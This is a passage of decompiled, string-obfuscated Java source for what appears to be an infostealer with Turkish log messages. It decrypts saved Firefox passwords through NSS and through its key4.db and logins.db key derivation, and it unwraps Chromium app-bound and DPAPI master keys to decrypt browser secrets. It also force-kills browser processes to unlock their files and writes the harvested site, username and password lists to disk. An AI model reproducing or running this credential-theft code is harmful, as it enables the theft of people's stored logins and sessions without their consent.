        Path path3 = Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HHIJK08CWQMGXAM2XlxTFhkxHTdHPA9oHiw4AFc7Xlw="), new String[0]);
        Path path4 = Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA57NhkUMi0kRAo6QGxcRSxrQTZNPw=="), new String[0]);
        Path path5 = Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA52MgNRAjkkSyUxQUMBGDs0Aw=="), new String[0]);
        if (ipXbvnlzAGCN.i(path) && Files.exists(path4, new LinkOption[0])) {
            return path4;
        }
        if (Files.exists(path2, new LinkOption[0])) {
            return path2;
        }
        if (Files.exists(path3, new LinkOption[0])) {
            return path3;
        }
        if (Files.exists(path4, new LinkOption[0])) {
            return path4;
        }
        if (Files.exists(path5, new LinkOption[0])) {
            return path5;
        }
        return null;
    }

    private static void T(String string) {
        String string2;
        String string3;
        String string4 = System.getenv("PATH");
        if (string4 == null) {
            string4 = "";
        }
        if (!(string3 = string4.toLowerCase()).contains(string2 = string.toLowerCase())) {
            Kernel32.INSTANCE.SetEnvironmentVariable("PATH", string + ";" + string4);
        }
    }

    private static void c(Path path, String string) {
        Path path2 = path.resolve(string);
        if (!Files.exists(path2, new LinkOption[0])) {
            return;
        }
        try {
            System.load(path2.toAbsolutePath().toString());
        }
        catch (UnsatisfiedLinkError unsatisfiedLinkError) {

        }
    }

    private static NssLib a(Path path) throws IOException {
        Path path2 = path.getParent();
        String string = path2.toString();
        ipXbvnlzAGCN.T(string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("PQRHQw=="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("PhhOFzM+Vg=="), (String)string);
        NativeLibrary.addSearchPath((String)"mozavutil", (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("PQREAms="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("IxtXRA=="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("IxtQA2s="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("IAZYGSsuAA=="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("IBhSBDAgXUo="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("NQVRFT0nAA=="), (String)string);
        NativeLibrary.addSearchPath((String)ipXbvnlzAGCN.f("PQRHBSsiX0o="), (String)string);
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("PhhOFzM+Vlc7Xlw="));
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("PQREAmtlVxUz"));
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("IxtXRHEvXxU="));
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("IxtQA2tlVxUz"));
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("PQRHBSsiX0pxVlxe"));
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("IBhSBDAgXUpxVlxe"));
        ipXbvnlzAGCN.c(path2, ipXbvnlzAGCN.f("NQVRFT0nAFc7Xlw="));
        try {
            return (NssLib)Native.load((String)path.toAbsolutePath().toString(), NssLib.class);
        }
        catch (UnsatisfiedLinkError unsatisfiedLinkError) {
            throw new IOException(ipXbvnlzAGCN.f("HSRnUDMkUh1/VFFbWjo8VXI=") + unsatisfiedLinkError.getMessage(), unsatisfiedLinkError);
        }
    }

    private static String a(NssLib nssLib, String string, List<Memory> list) throws IOException {
        byte[] byArray;
        if (string == null || string.isEmpty()) {
            return "";
        }
        try {
            byArray = Base64.getDecoder().decode(string);
        }
        catch (IllegalArgumentException illegalArgumentException) {
            return "";
        }
        if (byArray.length == 0) {
            return "";
        }
        Memory memory = new Memory((long)byArray.length);
        memory.write(0L, byArray, 0, byArray.length);
        list.add(memory);
        SECItem.ByReference byReference = new SECItem.ByReference();
        byReference.type = 0;
        byReference.len = byArray.length;
        byReference.data = memory;
        byReference.write();
        SECItem.ByReference byReference2 = new SECItem.ByReference();
        byReference2.type = 0;
        byReference2.len = 0;
        byReference2.data = Pointer.NULL;
        byReference2.write();
        int n = nssLib.PK11SDR_Decrypt(byReference, byReference2, Pointer.NULL);
        if (n != 0) {
            throw new IOException(ipXbvnlzAGCN.f("AzwFQQwPYSYbV1NATy8sTzRAOhtRFH88Wg03ElNdUjp4") + n);
        }
        byReference2.read();
        if (byReference2.data == null || byReference2.len <= 0) {
            return "";
        }
        byte[] byArray2 = byReference2.data.getByteArray(0L, byReference2.len);
        String string2 = new String(byArray2, StandardCharsets.UTF_8);
        int n2 = string2.indexOf(0);
        if (n2 >= 0) {
            string2 = string2.substring(0, n2);
        }
        return string2;
    }

    private static String b(Path path) {
        NssLib nssLib;
        Path path2 = ipXbvnlzAGCN.e(path);
        if (path2 == null) {
            System.err.println(ipXbvnlzAGCN.f("HSRnUDEkR1k5XUVcUn8+ACABIwVbFjYnVkN/") + String.valueOf(path));
            return "";
        }
        Path path3 = path.resolve(ipXbvnlzAGCN.f("PxhTGTE4HRMsXV4="));
        if (!Files.exists(path3, new LinkOption[0])) {
            return "";
        }
        System.out.println(ipXbvnlzAGCN.f("HSRnUBsHf0N/") + String.valueOf(path2));
        System.out.println(ipXbvnlzAGCN.f("FR5GFTkkS1kvQF9UXzM9VXI=") + String.valueOf(path));
        try {
            nssLib = ipXbvnlzAGCN.a(path2);
        }
        catch (IOException iOException) {
            System.err.println(ipXbvnlzAGCN.f("HSRnUDMkUh1/V0JAWS1iTw==") + iOException.getMessage());
            return "";
        }
        ArrayList<Memory> arrayList = new ArrayList<Memory>();
        try {
            JsonNode jsonNode;
            String string = path.toAbsolutePath().normalize().toString();
            int n = nssLib.NSS_Init(string);
            if (n != 0) {
                System.err.println(ipXbvnlzAGCN.f("HSRnLxYlWg1/VFFbWjo8TyVIJx8UEzAvVlk=") + n + " for " + string);
                String string2 = "";
                return string2;
            }
            try {
                jsonNode = new ObjectMapper().readTree(Files.readString((Path)path3));
            }
            catch (IOException iOException) {
                System.err.println(ipXbvnlzAGCN.f("PxhTGTE4HRMsXV4SRj4qHDcBNgVGHy1xEw==") + iOException.getMessage());
                String string3 = "";
                try {
                    nssLib.NSS_Shutdown();
                    return string3;
                }
                catch (UnsatisfiedLinkError unsatisfiedLinkError) {

                }
                return string3;
            }
            JsonNode jsonNode2 = jsonNode.path(ipXbvnlzAGCN.f("PxhTGTE4"));
            if (!jsonNode2.isArray()) {
                String string4 = "";
                return string4;
            }
            System.out.println(ipXbvnlzAGCN.f("PxhTGTE4HRMsXV4SUzEsHTtEIE0U") + jsonNode2.size());
            StringBuilder stringBuilder = new StringBuilder();
            for (JsonNode jsonNode3 : jsonNode2) {
                String string5 = jsonNode3.path("hostname").asText(jsonNode3.path("host").asText("(unknown)"));
                stringBuilder.append(string5).append(" <|> ");
                try {
                    String string6 = ipXbvnlzAGCN.a(nssLib, jsonNode3.path(ipXbvnlzAGCN.f("NhlXAiY7Rxw7Z0NXRDE5Ajc=")).asText(""), arrayList);
                    String string7 = ipXbvnlzAGCN.a(nssLib, jsonNode3.path(ipXbvnlzAGCN.f("NhlXAiY7Rxw7YlFBRSg3HTY=")).asText(""), arrayList);
                    stringBuilder.append(string6).append(" <|> ").append(string7).append(System.lineSeparator());
                }
                catch (IOException iOException) {
                    stringBuilder.append(ipXbvnlzAGCN.f("FxJXAiY7R1k6QEJdRGV4")).append(iOException.getMessage()).append(System.lineSeparator());
                }
            }
            String string8 = stringBuilder.toString();
            return string8;
        }
        finally {
            try {
                nssLib.NSS_Shutdown();
            }
            catch (UnsatisfiedLinkError unsatisfiedLinkError) {}
        }
    }

    private static List<int[]> a(byte[] byArray, int n, int n2) {
        ArrayList<int[]> arrayList = new ArrayList<int[]>();
        int n3 = n;
        while (n3 + 2 <= n2) {
            int n4;
            int n5;
            int n6 = byArray[n3] & 0xFF;
            int n7 = byArray[n3 + 1] & 0xFF;
            if ((n7 & 0x80) != 0) {
                int n8 = n7 & 0x7F;
                if (n3 + 2 + n8 > n2) break;
                n5 = 0;
                for (int i2 = 0; i2 < n8; ++i2) {
                    n5 = n5 << 8 | byArray[n3 + 2 + i2] & 0xFF;
                }
                n4 = 2 + n8;
            } else {
                n5 = n7;
                n4 = 2;
            }
            arrayList.add(new int[]{n6, n3 + n4, n5});
            n3 += n4 + n5;
        }
        return arrayList;
    }

    private static Object[] a(byte[] byArray) {
        try {
            Object object22;
            List<int[]> list = ipXbvnlzAGCN.a(byArray, 0, byArray.length);
            if (list.isEmpty()) {
                return null;
            }
            int[] nArray = list.get(0);
            List<int[]> list2 = ipXbvnlzAGCN.a(byArray, nArray[1], nArray[1] + nArray[2]);
            if (list2.isEmpty()) {
                return null;
            }
            int[] nArray2 = list2.get(0);
            List<int[]> list3 = ipXbvnlzAGCN.a(byArray, nArray2[1], nArray2[1] + nArray2[2]);
            if (list3.size() < 2) {
                return null;
            }
            int[] nArray3 = list3.get(1);
            List<int[]> list4 = ipXbvnlzAGCN.a(byArray, nArray3[1], nArray3[1] + nArray3[2]);
            if (list4.size() < 2) {
                return null;
            }
            int[] nArray4 = list4.get(0);
            List<int[]> list5 = ipXbvnlzAGCN.a(byArray, nArray4[1], nArray4[1] + nArray4[2]);
            if (list5.size() < 2) {
                return null;
            }
            int[] nArray5 = list5.get(1);
            List<int[]> list6 = ipXbvnlzAGCN.a(byArray, nArray5[1], nArray5[1] + nArray5[2]);
            byte[] byArray2 = null;
            int n = 0;
            for (Object object22 : list6) {
                if (object22[0] == 4) {
                    byArray2 = Arrays.copyOfRange(byArray, object22[1], object22[1] + object22[2]);
                    continue;
                }
                if (object22[0] != 2) continue;
                int n2 = 0;
                for (int i2 = 0; i2 < object22[2]; ++i2) {
                    n2 = n2 << 8 | byArray[object22[1] + i2] & 0xFF;
                }
                if (n != 0) continue;
                n = n2;
            }
            Object object3 = list4.get(1);
            object22 = ipXbvnlzAGCN.a(byArray, (int)object3[1], (int)(object3[1] + object3[2]));
            byte[] byArray3 = null;
            for (int[] nArray6 : object22) {
                if (nArray6[0] != 4) continue;
                byArray3 = Arrays.copyOfRange(byArray, nArray6[1], nArray6[1] + nArray6[2]);
            }
            if (byArray3 == null) {
                return null;
            }
            Object object4 = null;
            if (list2.size() >= 2 && list2.get(1)[0] == 4) {
                int[] nArray6 = list2.get(1);
                object4 = Arrays.copyOfRange(byArray, nArray6[1], nArray6[1] + nArray6[2]);
            }
            return new Object[]{byArray2, n, byArray3, object4};
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static byte[] c(Path path) {
        Path path2 = path.resolve("key4.db");
        if (!Files.exists(path2, new LinkOption[0])) {
            return null;
        }
        try {
            Class.forName("org.sqlite.JDBC");
        }
        catch (ClassNotFoundException classNotFoundException) {
            System.err.println("sqlite JDBC yok: " + classNotFoundException.getMessage());
            return null;
        }
        String string = "jdbc:sqlite:" + path2.toAbsolutePath().toString().replace('\\', '/');
        try (Connection connection = DriverManager.getConnection(string);){
            Object object;
            Object object2;
            byte[] byArray = null;
            byte[] byArray2 = null;
            try (Object[] objectArray = connection.prepareStatement("SELECT item1, item2 FROM metaData WHERE id='password'");){
                object2 = objectArray.executeQuery();
                try {
                    if (object2.next()) {
                        byArray = object2.getBytes(1);
                        byArray2 = object2.getBytes(2);
                    }
                }
                finally {
                    if (object2 != null) {
                        object2.close();
                    }
                }
            }
            if (byArray == null || byArray2 == null) {
                objectArray = null;
                return objectArray;
            }
            objectArray = ipXbvnlzAGCN.a(byArray2);
            if (objectArray == null) {
                object2 = null;
                return object2;
            }
            object2 = (byte[])objectArray[0];
            int n = (Integer)objectArray[1];
            byte[] byArray3 = (byte[])objectArray[2];
            byte[] byArray4 = (byte[])objectArray[3];
            MessageDigest messageDigest = MessageDigest.getInstance("SHA-1");
            byte[] byArray5 = messageDigest.digest(byArray);
            byte[] byArray6 = ipXbvnlzAGCN.a(byArray5, (byte[])object2, n, 32);
            byte[] byArray7 = new byte[16];
            byArray7[0] = 4;
            byArray7[1] = 14;
            System.arraycopy(byArray3, 0, byArray7, 2, 14);
            byte[] byArray8 = ipXbvnlzAGCN.b(byArray6, byArray7, byArray4);
            if (byArray8 == null || byArray8.length < 14) {
                byte[] byArray9 = null;
                return byArray9;
            }
            String string2 = new String(byArray8, 0, 14, StandardCharsets.US_ASCII);
            if (!"password-check".equals(string2)) {
                System.err.println("NSS SDR password-check basarisiz (Primary Password olabilir)");
                byte[] byArray10 = null;
                return byArray10;
            }
            System.out.println("[BULUNDU] NSS SDR master key dogrulandi (password-check OK)");
            byte[] byArray11 = null;
            try (Object[] objectArray = connection.prepareStatement("SELECT a11 FROM nssPrivate WHERE a3 = X'61732d6c6f67696e732d6b6579'");){
                object = objectArray.executeQuery();
                try {
                    if (object.next()) {
                        byArray11 = object.getBytes(1);
                    }
                }
                finally {
                    if (object != null) {
                        object.close();
                    }
                }
            }
            if (byArray11 == null) {
                objectArray = null;
                return objectArray;
            }
            objectArray = ipXbvnlzAGCN.a(byArray11);
            if (objectArray == null) {
                object = null;
                return object;
            }
            object = (byte[])objectArray[0];
            int n2 = (Integer)objectArray[1];
            byte[] byArray12 = (byte[])objectArray[2];
            byte[] byArray13 = (byte[])objectArray[3];
            byte[] byArray14 = ipXbvnlzAGCN.a(byArray5, (byte[])object, n2, 32);
            byte[] byArray15 = new byte[16];
            byArray15[0] = 4;
            byArray15[1] = 14;
            System.arraycopy(byArray12, 0, byArray15, 2, 14);
            byte[] byArray16 = ipXbvnlzAGCN.b(byArray14, byArray15, byArray13);
            if (byArray16 == null || byArray16.length < 32) {
                byte[] byArray17 = null;
                return byArray17;
            }
            byte[] byArray18 = Arrays.copyOfRange(byArray16, 0, 32);
            System.out.println("[BULUNDU] 32 byte AES JWE anahtari (NSS SDR): " + ipXbvnlzAGCN.a(byArray18));
            byte[] byArray19 = byArray18;
            return byArray19;
        }
        catch (Exception exception) {
            System.err.println("extractAesKeyFromKey4Db hata: " + exception.getMessage());
            return null;
        }
    }

    private static byte[] a(byte[] byArray, byte[] byArray2, int n, int n2) throws Exception {
        Mac mac = Mac.getInstance("HmacSHA256");
        mac.init(new SecretKeySpec(byArray, "HmacSHA256"));
        int n3 = mac.getMacLength();
        int n4 = (n2 + n3 - 1) / n3;
        byte[] byArray3 = new byte[n2];
        byte[] byArray4 = new byte[byArray2.length + 4];
        System.arraycopy(byArray2, 0, byArray4, 0, byArray2.length);
        for (int i2 = 1; i2 <= n4; ++i2) {
            int n5;
            int n6;
            byArray4[byArray2.length] = (byte)(i2 >>> 24 & 0xFF);
            byArray4[byArray2.length + 1] = (byte)(i2 >>> 16 & 0xFF);
            byArray4[byArray2.length + 2] = (byte)(i2 >>> 8 & 0xFF);
            byArray4[byArray2.length + 3] = (byte)(i2 & 0xFF);
            byte[] byArray5 = mac.doFinal(byArray4);
            byte[] byArray6 = (byte[])byArray5.clone();
            for (n6 = 1; n6 < n; ++n6) {
                byArray5 = mac.doFinal(byArray5);
                for (n5 = 0; n5 < n3; ++n5) {
                    int n7 = n5;
                    byArray6[n7] = (byte)(byArray6[n7] ^ byArray5[n5]);
                }
            }
            n6 = (i2 - 1) * n3;
            n5 = Math.min(n3, n2 - n6);
            System.arraycopy(byArray6, 0, byArray3, n6, n5);
        }
        return byArray3;
    }

    private static byte[] b(byte[] byArray, byte[] byArray2, byte[] byArray3) {
        try {
            Cipher cipher = Cipher.getInstance("AES/CBC/NoPadding");
            cipher.init(2, (Key)new SecretKeySpec(byArray, "AES"), new IvParameterSpec(byArray2));
            return cipher.doFinal(byArray3);
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static String a(byte[] byArray) {
        StringBuilder stringBuilder = new StringBuilder();
        for (byte by : byArray) {
            stringBuilder.append(String.format("%02x", by & 0xFF));
        }
        return stringBuilder.toString();
    }

    private static String a(String string, byte[] byArray) {
        try {
            String[] stringArray = string.split("\\.");
            if (stringArray.length < 5) {
                return null;
            }
            String string2 = stringArray[0];
            byte[] byArray2 = ipXbvnlzAGCN.b(stringArray[2]);
            byte[] byArray3 = ipXbvnlzAGCN.b(stringArray[3]);
            byte[] byArray4 = ipXbvnlzAGCN.b(stringArray[4]);
            if (byArray2.length != 12 || byArray4.length != 16) {
                return null;
            }
            byte[] byArray5 = string2.getBytes(StandardCharsets.US_ASCII);
            Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
            cipher.init(2, (Key)new SecretKeySpec(byArray, "AES"), new GCMParameterSpec(128, byArray2));
            cipher.updateAAD(byArray5);
            cipher.update(byArray3);
            return new String(cipher.doFinal(byArray4), StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static byte[] b(String string) {
        String string2 = string.replace('-', '+').replace('_', '/');
        int n = (4 - string2.length() % 4) % 4;
        StringBuilder stringBuilder = new StringBuilder(string2);
        for (int i2 = 0; i2 < n; ++i2) {
            stringBuilder.append('=');
        }
        return Base64.getDecoder().decode(stringBuilder.toString());
    }

    private static String c(Path path) {
        Path path2 = path.resolve("logins.db");
        if (!Files.exists(path2, new LinkOption[0])) {
            return "";
        }
        byte[] byArray = ipXbvnlzAGCN.c(path);
        if (byArray == null) {
            System.err.println("[HATA] JWE anahtari bulunamadi! logins.db sifreleri cozulemez.");
            return "";
        }
        try {
            Class.forName("org.sqlite.JDBC");
        }
        catch (ClassNotFoundException classNotFoundException) {
            return "";
        }
        String string = "jdbc:sqlite:" + path2.toAbsolutePath().toString().replace('\\', '/');
        StringBuilder stringBuilder = new StringBuilder();
        int n = 0;
        int n2 = 0;
        try (Connection connection = DriverManager.getConnection(string);){
            String[] stringArray;
            block23: for (String string2 : stringArray = new String[]{"loginsL", "loginsM"}) {
                try (PreparedStatement preparedStatement = connection.prepareStatement("SELECT origin, secFields FROM " + string2 + " WHERE secFields IS NOT NULL");){
                    ResultSet resultSet = preparedStatement.executeQuery();
                    block24: while (true) {
                        while (resultSet.next()) {
                            String string3 = resultSet.getString(1);
                            String string4 = resultSet.getString(2);
                            if (string4 == null || !string4.startsWith("eyJ")) continue;
                            try {
                                String string5 = ipXbvnlzAGCN.a(string4, byArray);
                                if (string5 != null) {
                                    JsonNode jsonNode = new ObjectMapper().readTree(string5);
                                    String string6 = jsonNode.path("u").asText(jsonNode.path("username").asText(""));
                                    String string7 = jsonNode.path("p").asText(jsonNode.path("password").asText(""));
                                    stringBuilder.append(string3).append(" <|> ").append(string6).append(" <|> ").append(string7).append(System.lineSeparator());
                                    ++n;
                                    System.out.println("  [OK] " + string3 + " -> user=\"" + (string6.length() > 30 ? string6.substring(0, 30) : string6) + "\" pass=\"" + "*".repeat(Math.min(string7.length(), 8)) + "\"");
                                    continue block24;
                                }
                                ++n2;
                                System.err.println("  [BASARISIZ] " + string3 + " - JWE cozulemedi");
                                continue block24;
                            }
                            catch (Exception exception) {
                                ++n2;
                                System.err.println("  [BASARISIZ] " + string3 + " - " + exception.getMessage());
                            }
                        }
                        continue block23;
                        {
                            continue block24;
                            break;
                        }
                        break;
                    }
                    finally {
                        if (resultSet != null) {
                            resultSet.close();
                        }
                    }
                }
                catch (SQLException sQLException) {

                }
            }
        }
        catch (Exception exception) {
            System.err.println("getPasswordsFromLoginsDb hata: " + exception.getMessage());
        }
        System.out.println("getPasswordsFromLoginsDb: basarili " + n + " / basarisiz " + n2);
        return stringBuilder.toString();
    }

    private static List<String> d(Path path) {
        String string;
        String string2 = ipXbvnlzAGCN.b(path);
        String string3 = string2 + (string = ipXbvnlzAGCN.c(path));
        if (string3.isEmpty()) {
            return List.of();
        }
        ArrayList<String> arrayList = new ArrayList<String>();
        for (String string4 : string3.split("\\R")) {
            if (string4.isBlank()) continue;
            arrayList.add(string4);
        }
        return arrayList;
    }

    private static void b(List<String> list, Path path) throws IOException {
        ipXbvnlzAGCN.g(path);
        try (BufferedWriter bufferedWriter = ipXbvnlzAGCN.a(path);){
            for (String string : list) {
                bufferedWriter.write(string);
                bufferedWriter.newLine();
            }
        }
    }

    private static JsonNode a(Path path) throws IOException {
        ObjectMapper objectMapper = new ObjectMapper();
        return objectMapper.readTree(Files.readString((Path)path));
    }

    public static byte[] c(byte[] byArray, String string) throws Exception {
        return ipXbvnlzAGCN.a(() -> ipXbvnlzAGCN.b(byArray, string));
    }

    private static f a(JsonNode jsonNode) throws Exception {
        byte[] byArray;
        String string;
        byte[] byArray2 = new byte[]{};
        byte[] byArray3 = new byte[]{};
        JsonNode jsonNode2 = jsonNode.path(ipXbvnlzAGCN.f("PARrEy0yQw0=")).path(ipXbvnlzAGCN.f("MgdELz0kRhc7bVVcVS0hHyZENyhfFSY="));
        if (jsonNode2.isTextual()) {
            string = jsonNode2.asText().replace("\"", "");
            byArray = ipXbvnlzAGCN.c(string);
            byte[] byArray4 = ipXbvnlzAGCN.a(() -> ipXbvnlzAGCN.a(byArray));
            if (byArray4 == null || byArray4.length == 0) {
                throw new IOException(ipXbvnlzAGCN.f("EidkMn8tWgssRhB2Zh4IJnJFNhRGCS8/Ex8+W1xXUg=="));
            }
            byte[] byArray5 = ipXbvnlzAGCN.a(byArray4);
            if (byArray5 == null || byArray5.length == 0) {
                throw new IOException(ipXbvnlzAGCN.f("EidkMn84VhowXFQScg8ZPxsBNxJXAiY7R1k5U1leUzs="));
            }
            System.out.println(ipXbvnlzAGCN.f("Fyd1IBZrVxw8QElCQn8XJHwBGBJNUD0nXBt/QVlIU2V4") + byArray5.length);
            int n = byArray5.length;
            i i2 = ipXbvnlzAGCN.d(byArray5);
            int n2 = i2.D;
            if (n2 == 1 || n2 == 2 || n2 == 3 || n2 == 4) {
                byArray2 = ipXbvnlzAGCN.a(i2, h);
                System.out.println("Key blob flag: " + n2 + " (" + ipXbvnlzAGCN.a(n2) + ")");
            } else {
                byte[] byArray6 = Arrays.copyOfRange(byArray5, n - 61, n);
                byArray2 = Arrays.copyOfRange(byArray6, byArray6.length - 32, byArray6.length);
                System.out.println("Key blob fallback used (flag=" + n2 + ").");
            }
            System.out.println("v20 master key size: " + byArray2.length + " bytes");
        }
        if ((string = jsonNode.path(ipXbvnlzAGCN.f("PARrEy0yQw0=")).path(ipXbvnlzAGCN.f("NhlXAiY7Rxw7bVtXTw=="))).isTextual() && (byArray = Base64.getDecoder().decode(string.asText())).length > 5) {
            byArray3 = ipXbvnlzAGCN.a(Arrays.copyOfRange(byArray, 5, byArray.length));
            System.out.println("v10 master key size: " + byArray3.length + " bytes");
        }
        return new f(byArray2, byArray3);
    }

    private static i d(byte[] byArray) {
        ByteBuffer byteBuffer = ByteBuffer.wrap(byArray).order(ByteOrder.LITTLE_ENDIAN);
        int n = byteBuffer.getInt();
        byte[] byArray2 = ipXbvnlzAGCN.a(byteBuffer, n);
        int n2 = byteBuffer.getInt();
        if (n + n2 + 8 != byArray.length) {
            throw new IllegalArgumentException("Invalid key blob length");
        }
        i i2 = new i();
        i2.e = byArray2;
        i2.D = byteBuffer.get() & 0xFF;
        if (i2.D == 1 || i2.D == 2) {
            ipXbvnlzAGCN.a(i2, byteBuffer);
        } else if (i2.D == 3 || i2.D == 4) {
            ipXbvnlzAGCN.b(i2, byteBuffer);
        }
        return i2;
    }

    private static String a(byte[] byArray, f f2) {
        byte[] byArray2;
        if (byArray == null || byArray.length < 15) {
            return "";
        }
        boolean bl = ipXbvnlzAGCN.a(byArray);
        byte[] byArray3 = byArray2 = bl ? f2.c : f2.d;
        if (byArray2.length != 32) {
            return "";
        }
        try {
            byte[] byArray4 = Arrays.copyOfRange(byArray, 3, 15);
            byte[] byArray5 = Arrays.copyOfRange(byArray, 15, byArray.length);
            if (byArray5.length < 16) {
                return "";
            }
            SecretKeySpec secretKeySpec = new SecretKeySpec(byArray2, ipXbvnlzAGCN.f("EjJn"));
            Cipher cipher = Cipher.getInstance(f);
            cipher.init(2, (Key)secretKeySpec, new GCMParameterSpec(128, byArray4));
            byte[] byArray6 = cipher.doFinal(byArray5);
            if (byArray6.length < 32) {
                return new String(byArray6, StandardCharsets.UTF_8);
            }
            return new String(Arrays.copyOfRange(byArray6, 32, byArray6.length), StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return "";
        }
    }

    private static byte[] c(String string) {
        byte[] byArray = Base64.getDecoder().decode(string);
        if (byArray.length < 4) {
            throw new IllegalArgumentException(ipXbvnlzAGCN.f("GhlCETMiV1k+QkBtVDAtATZ+NhlXAiY7Rxw7bVtXT380CjxGJx8="));
        }
        byte[] byArray2 = Arrays.copyOfRange(byArray, 0, 4);
        byte[] byArray3 = new byte[]{65, 80, 80, 66};
        if (!Arrays.equals(byArray2, byArray3)) {
            throw new IllegalArgumentException("APPB prefix not found");
        }
        return Arrays.copyOfRange(byArray, 4, byArray.length);
    }

    private static byte[] a(byte[] byArray) {
        return Crypt32Util.cryptUnprotectData((byte[])byArray);
    }

    private static void h(Path path) throws IOException {
        if (Files.isDirectory(path, new LinkOption[0])) {
            try (Stream<Path> stream = Files.list(path);){
                for (Path path2 : stream.toList()) {
                    ipXbvnlzAGCN.h(path2);
                }
            }
        }
        Files.deleteIfExists(path);
    }

    private static boolean a(IOException iOException) {
        String string = iOException.getMessage();
        if (string == null) {
            return false;
        }
        String string2 = string.toLowerCase();
        return string2.contains("being used by another process") || string2.contains("process cannot access the file") || string2.contains("access is denied");
    }

    private static List<String> a(d d2) {
        ArrayList<String> arrayList = new ArrayList<String>();
        if (d2.Q != null && !d2.Q.isBlank()) {
            arrayList.add(d2.Q);
        }
        return arrayList;
    }

    private static boolean j(String string) {
        if (string == null || string.isBlank()) {
            return false;
        }
        String string2 = string.trim().toLowerCase();
        try {
            return ProcessHandle.allProcesses().anyMatch(processHandle -> {
                try {
                    return processHandle.info().command().map(string2 -> Paths.get(string2, new String[0]).getFileName().toString().toLowerCase().equals(string2)).orElse(false);
                }
                catch (Exception exception) {
                    return false;
                }
            });
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static boolean a(d d2) {
        for (String string : ipXbvnlzAGCN.a(d2)) {
            if (!ipXbvnlzAGCN.j(string)) continue;
            return true;
        }
        return false;
    }

    private static void a(d d2, long l2) {
        List<String> list = ipXbvnlzAGCN.a(d2);
        if (list.isEmpty()) {
            return;
        }
        long l3 = System.currentTimeMillis() + Math.max(500L, l2);
        while (System.currentTimeMillis() < l3) {
            boolean bl = false;
            for (String string : list) {
                if (!ipXbvnlzAGCN.j(string)) continue;
                bl = true;
                break;
            }
            if (!bl) {
                return;
            }
            ipXbvnlzAGCN.b(d2);
            ipXbvnlzAGCN.a(300L);
        }
    }

    private static boolean b(d d2) {
        try {
            if (d2.u) {
                if (!Files.isDirectory(d2.d, new LinkOption[0])) {
                    return false;
                }
                try (Stream<Path> stream = Files.list(d2.d);){
                    boolean bl = stream.anyMatch(path -> Files.isDirectory(path, new LinkOption[0]));
                    return bl;
                }
            }
            if (d2.t) {
                return Files.isDirectory(d2.d, new LinkOption[0]);
            }
            Path path2 = d2.w();
            if (Files.exists(ipXbvnlzAGCN.a(d2.d), new LinkOption[0])) return true;
            if (Files.isDirectory(path2, new LinkOption[0])) return true;
            return false;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static boolean c(d d2) {
        if (ipXbvnlzAGCN.d(d2)) {
            return true;
        }
        if (ipXbvnlzAGCN.a(d2)) {
            return true;
        }
        return ipXbvnlzAGCN.b(d2);
    }

    private static void a(d d2) {
        if (!ipXbvnlzAGCN.a(d2) && !ipXbvnlzAGCN.d(d2)) {
            return;
        }
        ipXbvnlzAGCN.b(d2);
        ipXbvnlzAGCN.a(d2, 12000L);
        ipXbvnlzAGCN.a(500L);
    }

    private static boolean d(d d2) {
        try {
            if (d2.u) {
                Path path = d2.d.getParent().resolve("profiles.ini");
                if (Files.exists(path, new LinkOption[0])) {
                    return true;
                }
                if (!Files.isDirectory(d2.d, new LinkOption[0])) {
                    return false;
                }
                try (Stream<Path> stream = Files.list(d2.d);){
                    boolean bl = stream.findAny().isPresent();
                    return bl;
                }
            }
            if (!d2.t) return Files.exists(ipXbvnlzAGCN.a(d2.d), new LinkOption[0]);
            if (Files.exists(d2.x(), new LinkOption[0])) return true;
            if (Files.isDirectory(d2.d, new LinkOption[0])) return true;
            return false;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static void b(d d2) {
        for (String string : ipXbvnlzAGCN.a(d2)) {
            try {
                Process process = new ProcessBuilder(ipXbvnlzAGCN.f("JxZHGzQiXxU="), ipXbvnlzAGCN.f("fDE="), ipXbvnlzAGCN.f("fCM="), ipXbvnlzAGCN.f("fD55"), string).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
                process.waitFor(1L, TimeUnit.SECONDS);
            }
            catch (Exception exception) {}
        }
        ipXbvnlzAGCN.a(300L);
    }

    private static List<String> e() {
        return List.of((Object)ipXbvnlzAGCN.f("Nx5HEzA5V1c6SlU="), (Object)ipXbvnlzAGCN.f("Nx5HEzA5Vxo+XFFAT3E9Fzc="), (Object)ipXbvnlzAGCN.f("Nx5HEzA5Vx06RFVeWS81CjxVfRJMFQ=="), (Object)ipXbvnlzAGCN.f("Nx5HEzA5VwkrUB5XTjo="));
    }

    private static boolean l() {
        for (String string : ipXbvnlzAGCN.e()) {
            if (!ipXbvnlzAGCN.j(string)) continue;
            return true;
        }
        return false;
    }

    private static void b(long l2) {
        long l3 = System.currentTimeMillis() + Math.max(500L, l2);
        while (System.currentTimeMillis() < l3) {
            if (!ipXbvnlzAGCN.l()) {
                return;
            }
            ipXbvnlzAGCN.K();
            ipXbvnlzAGCN.a(350L);
        }
    }

    private static void J() {
        try {
            ipXbvnlzAGCN.I();
